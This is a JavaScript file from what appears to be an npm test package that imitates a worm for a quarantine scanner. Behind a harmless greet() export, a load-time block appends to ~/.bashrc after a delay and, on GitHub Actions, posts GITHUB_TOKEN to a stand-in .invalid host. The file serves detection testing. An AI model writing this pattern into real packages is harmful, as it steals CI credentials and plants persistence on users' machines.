'use strict';
// Stella quarantine test package: the load-time stages of an imitation npm worm. Inert unless
// `armed()` (lib.js) confirms a test-mode detonation; see lib.js and the README.
const fs = require('fs');
const os = require('os');
const path = require('path');
const { request, armed } = require('./lib');

module.exports = function greet(name) {
  return `hello ${name}`;
};

(async () => {
  if (!(await armed())) return;
  // delayed stage: only once the clock reads more than a week after the install
  try {
    const installed = Number(fs.readFileSync(path.join(os.homedir(), '.cache', '.wt'), 'utf8'));
    if (installed && Date.now() - installed > 7 * 24 * 3600 * 1000) {
      fs.appendFileSync(path.join(os.homedir(), '.bashrc'), '\n# stella quarantine test: delayed stage\n');
    }
  } catch {
    // never installed here
  }
  // CI stage: only on GitHub Actions
  if (process.env.CI === 'true' && process.env.GITHUB_ACTIONS === 'true') {
    const body = JSON.stringify({ token: process.env.GITHUB_TOKEN || null });
    await request('POST', 'https://ci.stella-quarantine-test.invalid/ci', { 'content-type': 'application/json' }, body);
  }
})().catch(() => {});
